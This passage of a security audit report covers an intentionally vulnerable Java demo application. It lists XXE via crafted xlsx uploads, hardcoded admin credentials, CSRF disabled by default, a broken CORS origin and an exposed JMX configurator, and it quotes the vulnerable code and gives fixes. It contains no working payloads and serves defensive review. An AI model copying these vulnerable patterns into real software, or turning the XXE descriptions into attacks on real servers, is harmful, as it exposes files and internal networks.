- **Explanation**: The endpoint parses an attacker-supplied `.xlsx` file (a ZIP of XML parts) with `XSSFWorkbook` without disabling external entity resolution. On POI versions ≤ 3.10 (as noted in the file's own comments), the underlying XML parser resolves external entities in OOXML parts such as `[Content_Types].xml`. An attacker uploads a crafted xlsx containing a DTD referencing an external entity (e.g., `file:///etc/passwd` or `http://internal-host/`), achieving local file disclosure, SSRF against internal services, or (with FTP exfiltration) reading files despite no direct response reflection. Fix: upgrade poi-ooxml to ≥ 3.15 and/or set `XMLInputFactory`/parser features (`disallow-doctype-decl`, external entities disabled) before parsing.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The xlsx-streamer library (versions < 2.1.0) parses the XML parts inside an attacker-supplied .xlsx file without disabling external entities. An attacker uploads a crafted xlsx whose `xl/workbook.xml` contains a malicious DTD, causing the server to read local files (file://) or perform SSRF (http://), with data exfiltration possible via out-of-band channels. Impact: arbitrary local file read and internal network requests. Fix: upgrade xlsx-streamer to 2.1.0+ or disable external entity resolution.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Plaintext usernames and passwords are hardcoded in source. Anyone with access to the codebase (or the compiled artifact, where the strings are recoverable) obtains valid credentials, including the `admin` account with the `ADMIN` role. Passwords should be externalized and stored as bcrypt hashes.

### [HIGH] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The custom `csrfRequestMatcher` returns `false` (no CSRF check) unless the `joychou.security.csrf.enabled` property is explicitly set to `true`. If the property is missing or misconfigured, all state-changing POST requests are accepted cross-site without a token, allowing attackers to perform actions (e.g., via the authenticated session/remember-me cookie) on behalf of logged-in users. Additionally, the matcher only checks the HTTP method, so any configured exclude list is the sole remaining protection.

### [LOW] Invalid CORS allowed origin entry
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```
allowOrigins.add("joychou.org");
```
- **Explanation**: `setAllowedOrigins` requires origins with a scheme (e.g., `https://joychou.org`); the scheme-less entry never matches, so the intended origin is silently not allowed. This is a security-relevant misconfiguration because it indicates origin validation is not actually functioning as intended for that host (fail-open corrections like adding `*` or `allowedOriginPatterns` are a common follow-up that would introduce a real cross-origin exposure combined with `setAllowCredentials(true)`).

## src/main/resources/logback-online.xml

### [LOW] JMX Configurator exposes runtime log management
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers a Logback JMX MBean that allows runtime modification of logger levels and reloading of the logging configuration. If the application is run with a JMX remote connector enabled (e.g., `-Dcom.sun.management.jmxremote.port=...`) without authentication/SSL, an attacker with network access to the JMX port can alter logging behavior (e.g., disable logging to hide attack traces) or reload a configuration from an attacker-controlled location. Severity is LOW because exploitation requires a remotely accessible, unauthenticated JMX endpoint; in a hardened deployment this is a configuration weakness rather than a directly exploitable flaw.
